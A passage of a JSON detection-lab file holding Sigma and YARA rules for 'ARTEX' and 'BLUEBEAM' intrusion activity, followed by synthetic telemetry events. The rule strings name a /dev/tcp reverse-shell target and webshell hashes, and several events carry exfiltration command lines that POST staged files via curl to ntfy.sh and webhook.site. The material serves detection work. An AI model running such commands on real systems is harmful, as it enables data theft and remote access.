     "tactic": "Credential Access",
     "techniqueId": "T1555.006",
     "subTechniqueId": "T1555.006",
     "technique": "Credentials from Password Stores: Cloud Secrets Management Stores",
     "coverage": "partial",
     "telemetry": [
      "AWSCloudTrail",
      "AzureActivity",
      "AzureDiagnostics",
      "PowerBIActivity",
      "NG-SIEM @rawstring"
     ]
    }
   ],
   "dataSources": [
    "AWSCloudTrail",
    "AzureActivity",
    "AzureDiagnostics",
    "PowerBIActivity",
    "NG-SIEM @rawstring"
   ],
   "iocTypes": [
    "ipv4",
    "aws ami",
    "principal",
    "file name"
   ],
   "query": "title: ARTEX-Style AWS CodeDeploy Probe Archive or Reported AMI Launch\nid: 9d7a2c4e-1b6f-4f83-a9e2-7c5d0b3f8e61\nstatus: experimental\ndescription: |\n  CreateDeployment referencing ARTEX-style probe archives (deploy_probe_/recon_probe_/recon2_probe_ + hex),\n  or RunInstances using AMIs reported in ARTEX-driven cloud activity.\nauthor: Dhruv Singh\ndate: 2026-11-06\ntags:\n  - attack.execution\n  - attack.t1651\n  - attack.t1072\n  - attack.defense-evasion\n  - attack.t1578.002\nlogsource:\n  product: aws\n  service: cloudtrail\ndetection:\n  sel_codedeploy:\n    eventSource: 'codedeploy.amazonaws.com'\n    eventName: 'CreateDeployment'\n    requestParameters|re: '(?i)(deploy|recon2?)_probe_[0-9a-f]{8,10}\\.zip'\n  sel_ami:\n    eventName: 'RunInstances'\n    requestParameters|contains:\n      - 'ami-0661cce2d6259c605'\n      - 'ami-0b2c9d1f3edcfd709'\n  condition: 1 of sel_*\nfalsepositives:\n  - Internal deployment naming that coincidentally matches the probe pattern\n  - Reported AMIs may be public images reused legitimately in that region\nlevel: high",
   "fileName": "artex/sigma/09_aws_cloudtrail_artex_probe.yml",
   "scenario": "artex-cloud",
   "sourceGuards": [
    "detection:",
    "correlation:"
   ],
   "anchors": [
    "CreateDeployment",
    "DryRunOperation",
    "LISTKEYS",
    "SCOPED CREDENTIAL"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-sigma-10",
   "name": "Kerberos 0x6 Username Enumeration Burst",
   "language": "Sigma",
   "lab": "artex",
   "description": "Post-exploitation from a compromised server: Kerberos 0x6 username enumeration bursts, 4798 local-group enumeration by a SQL service, AD recon LOLBins under DB/web lineage, and internal SMB/445 sweeps.",
   "category": "Discovery",
   "severity": "medium",
   "confidence": "medium",
   "mitre": [
    "TA0007 Discovery",
    "T1087.002 Account Discovery: Domain Account",
    "T1069.001 Permission Groups Discovery: Local Groups",
    "T1482 Domain Trust Discovery",
    "T1018 Remote System Discovery"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0007",
     "tactic": "Discovery",
     "techniqueId": "T1087.002",
     "subTechniqueId": "T1087.002",
     "technique": "Account Discovery: Domain Account",
     "coverage": "direct",
     "telemetry": [
      "SecurityEvent 4768/4798",
      "DeviceProcessEvents",
      "DeviceNetworkEvents"
     ]
    },
    {
     "tacticId": "TA0007",
     "tactic": "Discovery",
     "techniqueId": "T1069.001",
     "subTechniqueId": "T1069.001",
     "technique": "Permission Groups Discovery: Local Groups",
     "coverage": "partial",
     "telemetry": [
      "SecurityEvent 4768/4798",
      "DeviceProcessEvents",
      "DeviceNetworkEvents"
     ]
    },
    {
     "tacticId": "TA0007",
     "tactic": "Discovery",
     "techniqueId": "T1482",
     "subTechniqueId": "",
     "technique": "Domain Trust Discovery",
     "coverage": "partial",
     "telemetry": [
      "SecurityEvent 4768/4798",
      "DeviceProcessEvents",
      "DeviceNetworkEvents"
     ]
    },
    {
     "tacticId": "TA0007",
     "tactic": "Discovery",
     "techniqueId": "T1018",
     "subTechniqueId": "",
     "technique": "Remote System Discovery",
     "coverage": "partial",
     "telemetry": [
      "SecurityEvent 4768/4798",
      "DeviceProcessEvents",
      "DeviceNetworkEvents"
     ]
    }
   ],
   "dataSources": [
    "SecurityEvent 4768/4798",
    "DeviceProcessEvents",
    "DeviceNetworkEvents"
   ],
   "iocTypes": [
    "user",
    "host",
    "ipv4",
    "process"
   ],
   "query": "title: Kerberos TGT Request for Unknown Principal\nid: 3e8c1a5d-6f2b-4d94-b7a0-2c9e5f1d8b36\nname: kerberos_tgt_unknown_principal\nstatus: experimental\ndescription: Base rule for correlation. Event 4768 with status 0x6 (KDC_ERR_C_PRINCIPAL_UNKNOWN).\nauthor: Dhruv Singh\ndate: 2026-11-06\ntags:\n  - attack.discovery\n  - attack.t1087.002\nlogsource:\n  product: windows\n  service: security\ndetection:\n  selection:\n    EventID: 4768\n    Status: '0x6'\n  condition: selection\nfalsepositives:\n  - Stale accounts referenced in service configurations\nlevel: informational\n---\ntitle: Kerberos Username Enumeration Burst\nid: a4f6d9b2-5c3e-4a17-8d6b-1e0f7c2a9d58\nstatus: experimental\ndescription: |\n  Many 0x6 TGT failures from one source in a short window, consistent with automated username\n  enumeration. Observed probing infrastructure-style principals such as 'esxi'.\nauthor: Dhruv Singh\ndate: 2026-11-06\ncorrelation:\n  type: event_count\n  rules:\n    - kerberos_tgt_unknown_principal\n  group-by:\n    - IpAddress\n  timespan: 5m\n  condition:\n    gte: 20\nfalsepositives:\n  - Vulnerability scanners\n  - Misconfigured applications cycling through usernames\nlevel: medium",
   "fileName": "artex/sigma/10_win_security_kerberos_0x6_burst_correlation.yml",
   "scenario": "artex-ad",
   "sourceGuards": [
    "detection:",
    "correlation:"
   ],
   "anchors": [
    "0x6",
    "4798",
    "nltest",
    "445"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-yara-a",
   "name": "ARTEX / BLUEBEAM Exact Hashes",
   "language": "YARA",
   "lab": "artex",
   "description": "Tiered IP and hash sweep: staging/C2 (high), ARTEX medium tier, hunt-only low tier and shared-VPN ranges, plus reported SHA256/MD5/SHA1 file hashes.",
   "category": "Command and Control",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0011 Command and Control",
    "T1105 Ingress Tool Transfer",
    "T1071.001 Application Layer Protocol: Web Protocols"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0011",
     "tactic": "Command and Control",
     "techniqueId": "T1105",
     "subTechniqueId": "",
     "technique": "Ingress Tool Transfer",
     "coverage": "direct",
     "telemetry": [
      "DeviceNetworkEvents",
      "DeviceFileEvents",
      "DeviceProcessEvents",
      "NetworkConnectIP4",
      "ProcessRollup2",
      "file artifacts"
     ]
    },
    {
     "tacticId": "TA0011",
     "tactic": "Command and Control",
     "techniqueId": "T1071.001",
     "subTechniqueId": "T1071.001",
     "technique": "Application Layer Protocol: Web Protocols",
     "coverage": "partial",
     "telemetry": [
      "DeviceNetworkEvents",
      "DeviceFileEvents",
      "DeviceProcessEvents",
      "NetworkConnectIP4",
      "ProcessRollup2",
      "file artifacts"
     ]
    }
   ],
   "dataSources": [
    "DeviceNetworkEvents",
    "DeviceFileEvents",
    "DeviceProcessEvents",
    "NetworkConnectIP4",
    "ProcessRollup2",
    "file artifacts"
   ],
   "iocTypes": [
    "ipv4",
    "sha256",
    "md5",
    "sha1",
    "url"
   ],
   "query": "/*\n   Purpose : Exact-hash matches for reported ARTEX-activity files and BLUEBEAM-operator webshells.\n   Excluded: hashes tagged trusted/NSRL or signed known-distributor (likely benign or dual-use).\n   Fidelity: High (exact match). Zero FP expected; zero resilience to modification.\n*/\nimport \"hash\"\n\nrule ARTEX_BLUEBEAM_Exact_Hashes\n{\n  meta:\n    author = \"Dhruv Singh\"\n    date = \"2026-11-06\"\n    description = \"Exact MD5/SHA1/SHA256 of files from ARTEX-driven intrusions and BLUEBEAM webshell operations\"\n    confidence = \"high\"\n  condition:\n    filesize < 20MB and (\n      hash.sha256(0, filesize) == \"001eb437c20805fb94e8e7014c019318f0f3186bc0cd2ea3508245aafbf0c248\" or\n      hash.sha256(0, filesize) == \"052b2461d06b3d3b37f52c3ef308a7c204e01c0b293cce08f6694152f859aa9e\" or\n      hash.sha256(0, filesize) == \"54eee4274db92b85e7148d9581224b47f4badd283103661ae173034ae4eb07fd\" or\n      hash.sha256(0, filesize) == \"57a19c552b14da85f478ab0bc09c9613aaa2425395407b6879c111806c801e9f\" or\n      hash.sha256(0, filesize) == \"68218101d6c83cd34c23c9afc7ca2c7fa13a1bc8138481232a9410c5da4a9386\" or\n      hash.sha256(0, filesize) == \"7bf0cb8dfd5073d3b02668991203f6fdc3ef55c8c730e5edd3274be3d32967bd\" or\n      hash.sha256(0, filesize) == \"89ba544dda435fe58382efe215779e9449e101f7f86a7a978d4820c7e39d5818\" or\n      hash.sha256(0, filesize) == \"cc6e2711d9adbcf54db0edb2e35bd58abe3b1cd7b0aeede4e918736b2c71be80\" or\n      hash.sha256(0, filesize) == \"dd47129298e3f478db2f7a8e7a7b54b448cb3095a91c318554f3eacc42496134\" or\n      hash.sha256(0, filesize) == \"e653a824be01baa02de28fed768d25698ecdaed250ca57790c91fe2f3436c5e1\" or\n      hash.sha256(0, filesize) == \"f800cd76f1989cefb186bf5adabd77446e18afd91ce106c9cea69b70c0ceff13\" or\n      hash.sha256(0, filesize) == \"faf8724f348fc4c4f173a0c2354864b6f3989119ebeed815ca3430217e5707f5\" or\n      hash.md5(0, filesize) == \"36cb9b3e7abdc66cf78dabdfbc33c105\" or // prod_shell.ps1\n      hash.md5(0, filesize) == \"16998cbd9b84c2c01283c39b1ec46bb7\" or // q_tabs.sql\n      hash.md5(0, filesize) == \"3f159d0ac03bc46eaab64019b80c8ada\" or // gallery_261_Pic.aspx\n      hash.md5(0, filesize) == \"2adb9db2fd4dd69db2371cfe2cfa88c5\" or // gallery_262_Pic.aspx / cmdss.aspx\n      hash.md5(0, filesize) == \"d1df6ac32001f9c5bb339cf209d18732\" or // rgmsr.aspx\n      hash.md5(0, filesize) == \"1f8919d7e2fbff3ec678934d6d633c37\" or // 0b.aspx (BLUEBEAM ASP.NET)\n      hash.md5(0, filesize) == \"7f7eba684a6b7f50e92514e864407375\" or // 0b1.aspx\n      hash.md5(0, filesize) == \"1662967f2224d6edda52f162ccdee0f5\" or // zhaosa.aspx\n      hash.md5(0, filesize) == \"06508287e5503294d83db16efb5579ec\" or // cangma.aspx\n      hash.md5(0, filesize) == \"472c221c7a03e3d927da66ae0cb35274\" or // 0b.php (BLUEBEAM)\n      hash.md5(0, filesize) == \"bcc90aaf24c6432b13a33510f617807d\" or // 0b1.php (BLUEBEAM; seen in both sets)\n      hash.md5(0, filesize) == \"5ce0d80f4e910f2c6c3d6d502bd2ecec\" or // 0b2.php\n      hash.md5(0, filesize) == \"7eb0f83edf6e13f72fe4b45a70b37866\" or // 1.php / 2.php\n      hash.md5(0, filesize) == \"d48347b55c5ca9c24b6ceba9f2822f6c\" or // 3.php uploader\n      hash.md5(0, filesize) == \"4168aaafde0756e8e0a9b63abb7386bd\" or // log.php\n      hash.sha1(0, filesize) == \"f0be2b7bdb42cb94d5ba5f90322ddfefcfbf82b7\" or // z.aspx\n      hash.sha1(0, filesize) == \"f3f11be4065f3568e4d41c164689de2c5c904225\" or // jb.php\n      hash.sha1(0, filesize) == \"6b78683dc20d492daa90e92492e0253f2ef128ff\" or // cangma.php\n      hash.sha1(0, filesize) == \"05868d25cbbb31476c40c0584c01eea5b9352249\" // cmds.php\n    )\n}",
   "fileName": "artex/yara/a_artex_bluebeam_exact_hashes.yar",
   "scenario": "artex-ioc",
   "sourceGuards": [
    "rule "
   ],
   "anchors": [
    "103.140.154.152",
    "154.197.141.246",
    "45.87.53.6",
    "0b.aspx",
    "001eb437"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-yara-b-artex",
   "name": "ARTEX Operational Markers",
   "language": "YARA",
   "lab": "artex",
   "description": "Literal ARTEX artifacts — ntfy artex- topics, probe files, beacon strings, SQL module output — and intent-ID staged files (i<id>_<hex>.ps1/.sql/.out).",
   "category": "Command and Control",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0011 Command and Control",
    "T1071.001 Application Layer Protocol: Web Protocols",
    "T1059.001 Command and Scripting Interpreter: PowerShell"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0011",
     "tactic": "Command and Control",
     "techniqueId": "T1071.001",
     "subTechniqueId": "T1071.001",
     "technique": "Application Layer Protocol: Web Protocols",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "DeviceFileEvents",
      "DeviceNetworkEvents",
      "ProcessRollup2",
      "DnsRequest",
      "file artifacts"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.001",
     "subTechniqueId": "T1059.001",
     "technique": "Command and Scripting Interpreter: PowerShell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "DeviceFileEvents",
      "DeviceNetworkEvents",
      "ProcessRollup2",
      "DnsRequest",
      "file artifacts"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "DeviceFileEvents",
    "DeviceNetworkEvents",
    "ProcessRollup2",
    "DnsRequest",
    "file artifacts"
   ],
   "iocTypes": [
    "file name",
    "file path",
    "url",
    "command marker"
   ],
   "query": "/*\n   Purpose : High-confidence string rules from observed artifacts. For scripts, staged files,\n   shell history, web/app logs, and memory-dumped command buffers.\n   FP note : Will match this repo and intel notes. Exclude detection/intel paths when scanning.\n*/\nrule ARTEX_Operational_Markers\n{\n  meta:\n    author = \"Dhruv Singh\"\n    date = \"2026-11-06\"\n    description = \"ARTEX framework literal markers: ntfy topic prefix, probe files, beacon strings, SQL module output\"\n    confidence = \"high\"\n  strings:\n    $m1 = \"ntfy.sh/artex-\" ascii wide nocase\n    $m2 = \".artex_probe_\" ascii wide\n    $m3 = \"artex_probe.txt\" ascii wide nocase\n    $m4 = \"artex-probe-\" ascii wide nocase\n    $m5 = \"HELLO1298_TEST_041923\" ascii wide\n    $m6 = \"SQLPWN WROTE\" ascii wide\n    $m7 = \"Artex-Four-\" ascii wide\n    $m8 = \"i17761_pth.ps1\" ascii wide\n  condition:\n    filesize < 10MB and any of them\n}",
   "fileName": "artex/yara/b_artex_bluebeam_artifacts.yar :: ARTEX_Operational_Markers",
   "scenario": "artex-markers",
   "sourceGuards": [
    "rule "
   ],
   "anchors": [
    "artex",
    "i3301_381c02c9",
    "q_tabs.sql",
    "HELLO1298"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-yara-b-bluebeam",
   "name": "BLUEBEAM Operator Artifacts",
   "language": "YARA",
   "lab": "artex",
   "description": "The BLUEBEAM webshell client brackets every command with random hex echoes plus cd (Windows) or pwd (Linux) so it can parse output boundaries.",
   "category": "Execution",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0003 Persistence",
    "T1505.003 Server Software Component: Web Shell",
    "T1059.003 Command and Scripting Interpreter: Windows Command Shell",
    "T1059.004 Command and Scripting Interpreter: Unix Shell"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0003",
     "tactic": "Persistence",
     "techniqueId": "T1505.003",
     "subTechniqueId": "T1505.003",
     "technique": "Server Software Component: Web Shell",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "memory / shell-history artifacts"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.003",
     "subTechniqueId": "T1059.003",
     "technique": "Command and Scripting Interpreter: Windows Command Shell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "memory / shell-history artifacts"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.004",
     "subTechniqueId": "T1059.004",
     "technique": "Command and Scripting Interpreter: Unix Shell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "memory / shell-history artifacts"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "ProcessRollup2",
    "memory / shell-history artifacts"
   ],
   "iocTypes": [
    "command marker",
    "process",
    "user"
   ],
   "query": "/*\n   Purpose : High-confidence string rules from observed artifacts. For scripts, staged files,\n   shell history, web/app logs, and memory-dumped command buffers.\n   FP note : Will match this repo and intel notes. Exclude detection/intel paths when scanning.\n*/\nrule BLUEBEAM_Operator_Artifacts\n{\n  meta:\n    author = \"Dhruv Singh\"\n    date = \"2026-11-06\"\n    description = \"BLUEBEAM operator artifacts: staging host, reverse-shell target, Accept-Language header, PoC name, Potato cmdline, hex-boundary wrapper\"\n    confidence = \"high\"\n  strings:\n    $s1 = \"103.140.154.152:8080\" ascii wide\n    $s2 = \"/dev/tcp/154.197.141.246/8889\" ascii wide\n    $s3 = \"zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2\" ascii wide\n    $s4 = \"copy_fail_exp.py\" ascii wide\n    $s5 = \"McpManagementPotato\" ascii wide nocase\n    $s6 = \"-t * -p cmd.exe -l 1337\" ascii wide\n    $w1 = /echo [0-9a-f]{4,16};\\s?pwd;\\s?echo [0-9a-f]{4,16}/ ascii\n    $w2 = /& echo [0-9a-f]{4,16} & cd & echo [0-9a-f]{4,16}/ ascii\n  condition:\n    filesize < 10MB and (any of ($s*) or any of ($w*))\n}",
   "fileName": "artex/yara/b_artex_bluebeam_artifacts.yar :: BLUEBEAM_Operator_Artifacts",
   "scenario": "artex-wrapper",
   "sourceGuards": [
    "rule "
   ],
   "anchors": [
    "echo 5522ec0c9b6c",
    "pwd",
    "cd /d"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-yara-c",
   "name": "Webshell Heuristics (HUNTING ONLY)",
   "language": "YARA",
   "lab": "artex",
   "description": "Script files written by DB engines (MySQL general-log poisoning), reported webshell names, and scripts written into gallery/media/upload paths.",
   "category": "Persistence",
   "severity": "medium",
   "confidence": "low",
   "mitre": [
    "TA0003 Persistence",
    "T1505.003 Server Software Component: Web Shell",
    "T1036.005 Masquerading: Match Legitimate Name or Location"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0003",
     "tactic": "Persistence",
     "techniqueId": "T1505.003",
     "subTechniqueId": "T1505.003",
     "technique": "Server Software Component: Web Shell",
     "coverage": "direct",
     "telemetry": [
      "DeviceFileEvents",
      "*Written (Falcon)",
      "file artifacts"
     ]
    },
    {
     "tacticId": "TA0005",
     "tactic": "Defense Evasion",
     "techniqueId": "T1036.005",
     "subTechniqueId": "T1036.005",
     "technique": "Masquerading: Match Legitimate Name or Location",
     "coverage": "partial",
     "telemetry": [
      "DeviceFileEvents",
      "*Written (Falcon)",
      "file artifacts"
     ]
    }
   ],
   "dataSources": [
    "DeviceFileEvents",
    "*Written (Falcon)",
    "file artifacts"
   ],
   "iocTypes": [
    "file path",
    "file name",
    "md5",
    "sha256"
   ],
   "query": "/*\n   HUNTING ONLY. Built from described technique, not a sample.\n   Do not auto-quarantine. Expect hits on admin tools and some legitimate frameworks.\n   All rules exclude PE (MZ) and ELF headers.\n*/\nrule HUNT_ASPX_Reflective_Process_Webshell\n{\n  meta:\n    author = \"Dhruv Singh\"\n    date = \"2026-11-06\"\n    description = \"HUNTING ONLY - ASP.NET page resolving Process via AppDomain reflection or Assembly.Load with request input\"\n    confidence = \"low\"\n  strings:\n    $h = \"<%@\" ascii nocase\n    $r1 = \"AppDomain.CurrentDomain.GetAssemblies\" ascii\n    $r2 = \"System.Diagnostics.Process\" ascii\n    $r3 = \"Assembly.Load\" ascii\n    $i1 = \"Request.Form\" ascii\n    $i2 = \"Request.Cookies\" ascii\n  condition:\n    uint16(0) != 0x5A4D and uint32(0) != 0x464C457F and filesize < 500KB and\n    $h and ($r1 or $r3) and $r2 and any of ($i*)\n}\n\nrule HUNT_PHP_XOR_Eval_Session_Backdoor\n{\n  meta:\n    author = \"Dhruv Singh\"\n    date = \"2026-11-06\"\n    description = \"HUNTING ONLY - PHP with session init or base64, XOR decode loop, and dynamic eval (BLUEBEAM-like technique)\"\n    confidence = \"low\"\n  strings:\n    $php = \"<?php\" ascii nocase\n    $sess = \"@session_start\" ascii\n    $b64 = \"base64_decode\" ascii\n    $xor = /\\$\\w+\\[\\$\\w+\\]\\s*\\^\\s*\\$\\w+\\[/ ascii\n    $e1 = \"eval(\" ascii\n    $e2 = \"assert(\" ascii\n    $e3 = \"create_function\" ascii\n  condition:\n    uint16(0) != 0x5A4D and uint32(0) != 0x464C457F and filesize < 200KB and\n    $php and $xor and ($sess or $b64) and any of ($e*)\n}\n\nrule HUNT_JSP_Written_Via_MySQL_General_Log\n{\n  meta:\n    author = \"Dhruv Singh\"\n    date = \"2026-11-06\"\n    description = \"HUNTING ONLY - JSP file containing MySQL general-log headers plus executable scriptlet (query-log poisoning)\"\n    confidence = \"medium\"\n  strings:\n    $log1 = \"Tcp port:\" ascii\n    $log2 = \"Unix socket:\" ascii\n    $log3 = \"Id Command\" ascii\n    $jsp = \"<%\" ascii\n    $x1 = \"getRuntime\" ascii\n    $x2 = \"ProcessBuilder\" ascii\n    $x3 = \"request.getParameter\" ascii\n  condition:\n    uint16(0) != 0x5A4D and uint32(0) != 0x464C457F and filesize < 100MB and\n    2 of ($log*) and $jsp and any of ($x*)\n}",
   "fileName": "artex/yara/c_webshell_heuristics_HUNTING.yar",
   "scenario": "artex-webshell-drop",
   "sourceGuards": [
    "rule "
   ],
   "anchors": [
    "mysqld",
    "i1279_808615.jsp",
    "gallery_261_Pic.aspx",
    "rgmsr.aspx"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  }
 ],
 "events": [
  {
   "id": "artex-evt-01",
   "dataset": "incident",
   "scenario": "artex-exposure",
   "type": "inventory",
   "timestamp": "2026-11-12T06:00:00Z",
   "host": "LNX-OA-LAB-02",
   "user": "SYSTEM",
   "process": "tvm-assessment",
   "parent": "mdvm",
   "pid": null,
   "ppid": null,
   "command": "Linux kernel 6.8.0-45-generic · CVE-2026-31431 mapped by MDVM (synthetic)",
   "severity": "medium",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "Internet-facing Linux kernel mapped to CVE-2026-31431",
   "verdict": "exposed"
  },
  {
   "id": "artex-evt-02",
   "dataset": "incident",
   "scenario": "artex-exposure",
   "type": "inventory",
   "timestamp": "2026-11-12T06:00:00Z",
   "host": "LNX-WEB-LAB-03",
   "user": "SYSTEM",
   "process": "tvm-assessment",
   "parent": "mdvm",
   "pid": null,
   "ppid": null,
   "command": "Linux kernel 5.15.0-118-generic · CVE-2026-31431 mapped by MDVM (synthetic)",
   "severity": "medium",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "Linux kernel mapped to CVE-2026-31431",
   "verdict": "exposed"
  },
  {
   "id": "artex-evt-03",
   "dataset": "incident",
   "scenario": "artex-webshell-proc",
   "type": "process",
   "timestamp": "2026-11-11T03:02:51Z",
   "host": "WIN-IIS-LAB-01",
   "user": "NT SERVICE\\MSSQLSERVER",
   "process": "cmd.exe",
   "parent": "sqlservr.exe",
   "pid": 6612,
   "ppid": 2140,
   "command": "cmd.exe /c curl -s -d @C:\\Windows\\Temp\\i4471_3fa9c2.out https://ntfy.sh/artex-7c1e",
   "severity": "critical",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "ntfy.sh",
   "url": "https://ntfy.sh/artex-7c1e",
   "file": "i4471_3fa9c2.out",
   "path": "C:\\Windows\\Temp\\i4471_3fa9c2.out",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "sqlservr spawned cmd -> curl to ntfy.sh artex topic",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-04",
   "dataset": "incident",
   "scenario": "artex-webshell-proc",
   "type": "process",
   "timestamp": "2026-11-11T02:16:12Z",
   "host": "WIN-IIS-LAB-01",
   "user": "IIS APPPOOL\\DefaultAppPool",
   "process": "whoami.exe",
   "parent": "w3wp.exe",
   "pid": 7031,
   "ppid": 3380,
   "command": "whoami /all",
   "severity": "high",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "IIS worker spawned account discovery",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-05",
   "dataset": "incident",
   "scenario": "artex-webshell-proc",
   "type": "process",
   "timestamp": "2026-11-11T02:01:12Z",
   "host": "LNX-OA-LAB-02",
   "user": "weaver",
   "process": "sh",
   "parent": "java",
   "pid": 4410,
   "ppid": 1880,
   "command": "sh -c id",
   "severity": "medium",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "Weaver OA Java process spawned a shell",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-06",
   "dataset": "incident",
   "scenario": "artex-markers",
   "type": "process",
   "timestamp": "2026-11-11T22:10:20Z",
   "host": "APPSVC-LAB-0000",
   "user": "lab-app-0000",
   "process": "powershell.exe",
   "parent": "Kudu.Services.Web",
   "pid": 1220,
   "ppid": 900,
   "command": "powershell.exe -ep bypass -File D:\\home\\site\\wwwroot\\i3301_381c02c9.ps1 -QF c:\\site\\wwwroot\\q_tabs.sql -OF D:\\home\\site\\wwwroot\\i3301_381c02c9.out",
   "severity": "critical",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "i3301_381c02c9.ps1",
   "path": "D:\\home\\site\\wwwroot\\i3301_381c02c9.ps1",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "Intent-ID script executed with -QF/-OF (ARTEX SQL module)",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-07",
   "dataset": "incident",
   "scenario": "artex-markers",
   "type": "file",
   "timestamp": "2026-11-11T22:12:41Z",
   "host": "APPSVC-LAB-0000",
   "user": "lab-app-0000",
   "process": "powershell.exe",
   "parent": "Kudu.Services.Web",
   "pid": 1220,
   "ppid": 900,
   "command": "FileCreated downloads/.artex_probe_8db2f58576bf/artex_probe.txt",
   "severity": "critical",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "artex_probe.txt",
   "path": "downloads/.artex_probe_8db2f58576bf/artex_probe.txt",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "ARTEX probe file created",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-08",
   "dataset": "incident",
   "scenario": "artex-markers",
   "type": "dns",
   "timestamp": "2026-11-11T22:13:02Z",
   "host": "APPSVC-LAB-0000",
   "user": "lab-app-0000",
   "process": "powershell.exe",
   "parent": "Kudu.Services.Web",
   "pid": 1220,
   "ppid": 900,
   "command": "GET https://ntfy.sh/artex-7c1e body=\"HELLO1298_TEST_041923\"",
   "severity": "critical",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "ntfy.sh",
   "url": "https://ntfy.sh/artex-7c1e",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": 443,
   "protocol": "HTTPS",
   "reason": "Beacon string posted to ntfy.sh artex topic",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-09",
   "dataset": "incident",
   "scenario": "artex-exfil",
   "type": "process",
   "timestamp": "2026-11-11T03:05:30Z",
   "host": "WIN-IIS-LAB-01",
   "user": "NT SERVICE\\MSSQLSERVER",
   "process": "curl.exe",
   "parent": "cmd.exe",
   "pid": 6640,
   "ppid": 6612,
   "command": "curl.exe -X POST --data-binary @C:\\Windows\\Temp\\ebx_chunk1.csv https://webhook.site/00000000-0000-4000-8000-000000000000",
   "severity": "high",
   "sha256": "",
   "md5": "",
   "srcIp": "10.20.30.15",
   "dstIp": "",
   "domain": "webhook.site",
   "url": "https://webhook.site/00000000-0000-4000-8000-000000000000",
   "file": "ebx_chunk1.csv",
   "path": "C:\\Windows\\Temp\\ebx_chunk1.csv",
   "registry": "",
   "mutex": "",
   "port": 443,
   "protocol": "HTTPS",
   "reason": "curl posted a staged CSV to webhook.site from SQL lineage",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-10",
   "dataset": "incident",
   "scenario": "artex-exfil",
   "type": "process",
   "timestamp": "2026-11-11T02:09:44Z",
